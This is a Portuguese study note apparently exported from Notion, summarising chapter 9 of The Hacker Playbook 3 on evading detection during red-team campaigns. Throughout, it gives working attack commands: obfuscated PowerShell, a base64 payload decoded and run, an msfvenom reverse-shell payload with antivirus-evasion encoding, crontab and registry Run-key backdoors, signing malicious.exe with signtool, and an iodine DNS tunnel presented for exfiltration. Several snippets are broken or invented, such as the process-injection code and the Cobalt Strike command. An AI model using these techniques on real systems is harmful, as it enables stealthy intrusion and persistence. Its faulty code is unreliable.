---
tipo: referência
notion_id: 1c3b843c69aa8103b21eda16333ad508
fonte_url: https://app.notion.com/p/1c3b843c69aa8103b21eda16333ad508
titulo_original: 'Capítulo: Two-Minute Drill'
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- The Hacker Playbook 3
- Capítulos
tags_originais:
- Evitando a Detecção
ultima_edicao_origem: '2025-03-27T17:46:52.317Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/referencia
- origem/gds-defence
- estudo/capitulo
- tema/avaliacoes-e-escopo
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/The Hacker Playbook 3/Capítulos/Capítulo Two-Minute Drill 1c3b843c69aa8103b21eda16333ad508.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: capitulo
obra: The Hacker Playbook 3
capitulo: 9
ordem_leitura: 18
---
# 09 - Two-Minute Drill

[[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/00 - Índice - The Hacker Playbook 3|The Hacker Playbook 3]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/09 - Exercícios do capítulo 9|Prática]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/08 - Special Teams|← Anterior]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/10 - The Touchdown|Próximo →]]

Tags: Evitando a Detecção
Capítulo: 9

# Capítulo 9: Exercício de Dois Minutos - Evitando a Detecção

### **Introdução**

O sucesso de uma campanha de Red Team não se resume apenas à exploração de vulnerabilidades e comprometimento de sistemas; é igualmente importante evitar a detecção. Se uma equipe defensiva identificar sua presença na rede, suas ações serão bloqueadas e seu acesso será encerrado. Este capítulo cobre técnicas avançadas para permanecer despercebido, evitar ser detectado por soluções de segurança e manter a persistência em sistemas comprometidos.

Vamos explorar como ofuscar ferramentas, esconder atividades maliciosas e criar backdoors indetectáveis.

Espaço para **diagrama de ciclo de detecção e evasão em uma rede comprometida**.

---

### **Entendendo Soluções de Detecção**

Antes de aprender a evitar a detecção, é essencial entender como as ferramentas de defesa funcionam. As principais soluções de segurança que podem detectar suas atividades incluem:

- **Sistemas de Detecção de Intrusão (IDS)**: Como Snort ou Suricata, que monitoram o tráfego de rede em busca de atividades suspeitas.
- **Sistemas de Prevenção de Intrusão (IPS)**: Sistemas que não só detectam, mas também bloqueiam tráfego suspeito.
- **Soluções EDR (Endpoint Detection and Response)**: Como Carbon Black e CrowdStrike, que monitoram e registram atividades em endpoints.
- **Antivírus e Anti-Malware**: Soluções como Windows Defender ou Symantec que bloqueiam malware baseado em assinaturas ou comportamento.

Espaço para **imagem mostrando a arquitetura de um IDS/IPS**.

---

### **Ofuscação de Ferramentas**

Ofuscar suas ferramentas e payloads é uma das melhores maneiras de evitar a detecção por soluções de segurança baseadas em assinatura, como antivírus. Isso pode ser feito alterando a aparência do código malicioso para enganar mecanismos de análise.

### **Obfuscando PowerShell**

Muitas campanhas de Red Team usam PowerShell para execução de scripts maliciosos em ambientes Windows. No entanto, o uso não ofuscado do PowerShell pode ser facilmente detectado por sistemas EDR ou logs de segurança.

Um exemplo de comando PowerShell ofuscado:

```powershell
powershell
Copy code
$p = "p" + "ower" + "shell.exe"; $cmd = "-e " + "JABlAHgAaQB0AA=="; iex $p + $cmd

```

Ferramentas como **Invoke-Obfuscation** podem ser usadas para automatizar a ofuscação de scripts PowerShell, alterando as strings e comandos para evitar a detecção.

Exemplo de uso do **Invoke-Obfuscation**:

```powershell
powershell
Copy code
Invoke-Obfuscation
1) Token Obfuscation
2) String Obfuscation

```

Espaço para **captura de tela do Invoke-Obfuscation aplicando ofuscação em um script PowerShell**.

---

### **Criptografia e Codificação de Payloads**

Além da ofuscação, uma técnica eficaz é usar criptografia e codificação para ocultar payloads em trânsito e em repouso. O payload só será descriptografado no momento da execução, dificultando a detecção por soluções de segurança que examinam o disco ou o tráfego de rede.

Exemplo de criptografia e codificação com PowerShell:

```powershell
powershell
Copy code
$payload = "C:\Users\Public\payload.exe"
$bytes = [System.IO.File]::ReadAllBytes($payload)
$encoded = [Convert]::ToBase64String($bytes)

```

No momento da execução, o payload é decodificado e executado:

```powershell
powershell
Copy code
$decoded = [Convert]::FromBase64String($encoded)
[System.IO.File]::WriteAllBytes("C:\Users\Public\decoded.exe", $decoded)
Start-Process "C:\Users\Public\decoded.exe"

```

Espaço para **captura de tela de codificação e execução de um payload ofuscado**.

---

### **Evasão de EDR**

Os **EDRs (Endpoint Detection and Response)** se concentram em monitorar e registrar atividades suspeitas nos endpoints, detectando comportamento malicioso, como a execução de comandos não autorizados ou injeções de código. Uma das melhores formas de evadir EDRs é alterar o comportamento padrão de suas ferramentas, tornando-as menos detectáveis.

### **Técnicas de Evasão de EDR**

1. **Living Off The Land (LOTL)**: Usar ferramentas nativas do sistema, como PowerShell ou WMI, para evitar o uso de binários maliciosos externos.
2. **Thread Hijacking**: Em vez de criar novos processos que possam ser detectados, o thread hijacking sequestra um thread em execução em um processo legítimo, o que torna mais difícil a detecção por comportamento.
3. **Process Injection**: Injetar seu código em processos legítimos (como explorer.exe ou svchost.exe) é uma maneira de ocultar suas atividades.

Exemplo de injeção de processo usando PowerShell:

```powershell
powershell
Copy code
$Process = Get-Process svchost
$ThreadID = $Process.Threads[0].Id
$shellcode = [Byte[]] (0x90, 0x90, 0xcc) # Exemplo de shellcode
[System.Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $ThreadID, $shellcode.Length)

```

Espaço para **diagrama mostrando o processo de injeção de código em um processo legítimo**.

---

### **Redes Proxy e Evasão de IDS**

O **IDS (Intrusion Detection System)** monitora o tráfego de rede e procura por padrões de ataque conhecidos ou comportamento suspeito. Uma técnica comum de evasão de IDS é usar proxies ou VPNs para mascarar o tráfego e ofuscar sua origem.

### **Uso de Redes Proxy**

Os proxies podem ser usados para redirecionar o tráfego malicioso por meio de servidores de terceiros, dificultando a detecção. Ferramentas como **ProxyChains** podem ser configuradas para forçar todas as conexões a passarem por uma rede proxy.

Exemplo de configuração de ProxyChains:

```bash
bash
Copy code
proxychains nmap -sT -Pn 192.168.1.100

```

Isso força o Nmap a escanear a rede usando o proxy configurado, dificultando o rastreamento da origem real.

Espaço para **captura de tela de ProxyChains em operação durante um scan de rede**.

### **Fragmentação de Pacotes**

Outra técnica de evasão de IDS é fragmentar pacotes de rede para que o sistema de detecção não consiga reconstituir corretamente os pacotes e identificar o ataque. Ferramentas como o **Fragroute** permitem modificar e fragmentar pacotes TCP para evitar a detecção.

Exemplo de uso do Fragroute para fragmentar pacotes:

```bash
bash
Copy code
fragroute -f fragroute.conf

```

Espaço para **imagem ilustrando o fluxo de pacotes fragmentados para evasão de IDS**.

---

### **Anti-Virus Evasion**

O antivírus é uma barreira comum para malwares e backdoors, utilizando assinaturas e análises heurísticas para detectar comportamento malicioso. Uma técnica comum para contornar antivírus é modificar o código do malware ou criar **cryptors** que ofuscam e criptografam o payload.

### **Uso de MSFVenom com Evasão de Antivírus**

O **MSFVenom**, uma ferramenta do Metasploit, pode gerar payloads ofuscados para evitar a detecção por antivírus. Usando criptografia e ofuscação com MSFVenom, você pode criar payloads personalizados.

Exemplo de uso do MSFVenom para criar um payload ofuscado:

```bash
bash
Copy code
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -e x86/shikata_ga_nai -i 10 -f exe -o payload.exe

```

Neste exemplo, o encoder **shikata_ga_nai** é usado para ofuscar o payload.

Espaço para **captura de tela mostrando a criação de um payload ofuscado com MSFVenom**.

---

### **Backdoors Indetectáveis**

Manter a persistência em um sistema comprometido é fundamental para uma campanha de Red Team. No entanto, a persistência só será eficaz se o backdoor permanecer indetectado. Existem várias técnicas para criar backdoors que são difíceis de detectar ou remover.

### **Backdoor com Crontab (Linux)**

Em sistemas Linux, o **crontab** pode ser usado para agendar a execução de um script malicioso a cada reinicialização, garantindo persistência.

Exemplo de comando para criar um backdoor com crontab:

```bash
bash
Copy code
(crontab -l ; echo "@reboot /path/to/malicious_script.sh") | crontab -

```

Esse comando garante que o script será executado sempre que o sistema for reiniciado.

### **Backdoors no Registro do Windows**

No Windows, modificar o registro para executar um backdoor no login do usuário é uma técnica comum. Um exemplo de backdoor via registro:

```bash
bash
Copy code
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\malicious.exe"

```

Este comando insere um valor que executa o arquivo malicioso localizado em `C:\malicious.exe` sempre que o sistema é inicializado.

Espaço para **captura de tela mostrando a modificação do registro para persistência**.

---

### **Criação de Binários Ocultos**

A criação de binários maliciosos que imitam programas legítimos é outra técnica eficaz para evitar a detecção. Isso pode ser feito com ferramentas que modificam ou disfarçam os binários maliciosos, fazendo-os parecer legítimos para o usuário e para sistemas de detecção automatizada.

### **Uso de Binários Legítimos para Injeção**

Ferramentas como o **sRDI (Shellcode Reflective DLL Injection)** permitem injetar código malicioso em binários legítimos, tornando a detecção muito mais difícil, já que o código será executado dentro de um processo confiável.

Por exemplo, você pode pegar um binário legítimo do Windows, como **notepad.exe**, e injetar um shellcode dentro dele usando uma ferramenta de injeção de DLL:

```bash
bash
Copy code
sRDI.exe notepad.exe shellcode.bin

```

Isso torna o processo notepad.exe responsável pela execução do shellcode, disfarçando a atividade maliciosa.

Espaço para **diagrama mostrando injeção de código em binários legítimos**.

---

### **Uso de Certificados Digitais para Enganar Sistemas de Segurança**

Certificados digitais são usados para assinar código e garantir sua autenticidade. Atacantes avançados podem obter certificados legítimos ou falsificados para assinar seus malwares, tornando-os menos suspeitos para sistemas de detecção.

### **Assinando Executáveis com Certificados Digitais**

O **SignTool** é uma ferramenta do Windows que permite assinar executáveis com um certificado digital. Se um atacante conseguir obter um certificado legítimo ou criar um certificado falso, ele pode usá-lo para assinar binários maliciosos e enganar soluções de segurança.

Exemplo de comando para assinar um executável:

```bash
bash
Copy code
signtool sign /a /f certificate.pfx /p password /t http://timestamp.url /v malicious.exe

```

Neste exemplo, o binário malicioso **malicious.exe** é assinado com o certificado fornecido, dificultando a detecção por mecanismos de verificação de software.

Espaço para **captura de tela do uso do SignTool para assinar um binário**.

---

### **Criação de C2 (Comando e Controle) Evasivo**

O canal de comunicação entre o atacante e o sistema comprometido precisa ser seguro e indetectável. Muitos sistemas de detecção monitoram o tráfego de rede em busca de atividades suspeitas, especialmente quando estão relacionados a **C2 (Command and Control)**. O uso de técnicas furtivas pode garantir que o C2 permaneça operacional sem ser detectado.

### **Uso de HTTP/S para C2 Furtivo**

Um dos métodos mais usados para manter o C2 indetectável é através de comunicações criptografadas usando **HTTP/S**, disfarçando o tráfego malicioso como tráfego legítimo de navegação web.

Ferramentas como **Cobalt Strike** e **Merlin** utilizam comunicações por HTTP/S para ocultar o tráfego de C2, tornando-o difícil de diferenciar do tráfego web comum.

Exemplo de configuração de um **C2 HTTP/S** com Cobalt Strike:

```bash
bash
Copy code
cobaltstrike.server -c2 malwareserver -ssl

```

Espaço para **imagem ou diagrama mostrando tráfego HTTP/S criptografado para comunicação C2**.

---

### **Uso de C2 via DNS Tunneling**

O **DNS Tunneling** é uma técnica avançada para enviar e receber dados através de consultas DNS, uma forma de tráfego que normalmente não é monitorada com tanto rigor quanto o tráfego HTTP/S. Usando o DNS Tunneling, um atacante pode encapsular comandos e respostas dentro de consultas DNS, ocultando suas atividades.

Ferramentas como **Dnscat2** e **IODINE** são populares para implementar **C2 via DNS**.

Exemplo de uso do **IODINE** para criar um túnel DNS:

```bash
bash
Copy code
iodine -f -r dnsserver.com

```

Esse comando cria um túnel que permite exfiltrar dados e enviar comandos através de pacotes DNS.

Espaço para **diagrama de DNS Tunneling para comunicação de C2**.

---

### **Criação de Malwares Polimórficos**

Malwares polimórficos são aqueles que mudam sua assinatura sempre que são executados, dificultando a detecção por ferramentas baseadas em assinaturas, como antivírus. A cada execução, o código é ligeiramente modificado, de modo que o hash ou a assinatura muda, mas o comportamento malicioso permanece o mesmo.

### **Uso de Encoders no Metasploit para Polimorfismo**

O **Metasploit Framework** oferece encoders que podem ser usados para criar payloads polimórficos. Esses encoders permitem que o payload seja ofuscado ou modificado, o que faz com que ele escape de ferramentas de detecção baseadas em assinatura.

Exemplo de uso do MSFVenom com o encoder **shikata_ga_nai** para gerar um payload polimórfico:

```bash
bash
Copy code
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -e x86/shikata_ga_nai -i 10 -f exe -o polymorphic_payload.exe

```

Neste exemplo, o payload é codificado várias vezes, garantindo que cada execução gere uma versão única do binário.

Espaço para **captura de tela mostrando a criação de payloads polimórficos com MSFVenom**.

---

### **Detecção Baseada em Comportamento e Evasão**

Ferramentas de segurança modernas estão migrando de assinaturas baseadas em arquivos para **detecção baseada em comportamento**, que monitora o comportamento de processos e atividades do sistema para detectar atividades suspeitas. Para evadir essas ferramentas, é necessário ajustar o comportamento de suas ferramentas ou agir de forma a imitar processos legítimos.

### **Imitando Comportamento de Processos Legítimos**

Uma maneira eficaz de evadir detecção baseada em comportamento é usar ferramentas que imitam processos legítimos ou se integram a eles. Por exemplo, ao injetar um shellcode em um processo como **explorer.exe**, é mais difícil para o sistema de detecção reconhecer a ação como maliciosa.

Além disso, usar **técnicas de baixo perfil** (low-and-slow), realizando operações maliciosas em intervalos longos, pode ajudar a evitar que comportamentos anômalos sejam detectados.

Espaço para **imagem mostrando a comparação entre processos maliciosos e legítimos em uma ferramenta EDR**.

---

### **Conclusão**

Evadir a detecção em uma campanha de Red Team é tão crucial quanto comprometer o sistema. Sem técnicas adequadas para evitar soluções de segurança modernas, qualquer ataque será rapidamente identificado e neutralizado. Ao usar ofuscação, criptografia, modificação de comportamentos e canais de comunicação furtivos, você pode manter sua presença indetectável em uma rede comprometida e garantir que sua campanha seja bem-sucedida a longo prazo.

Espaço para **imagem final mostrando um resumo das técnicas de evasão discutidas neste capítulo**.
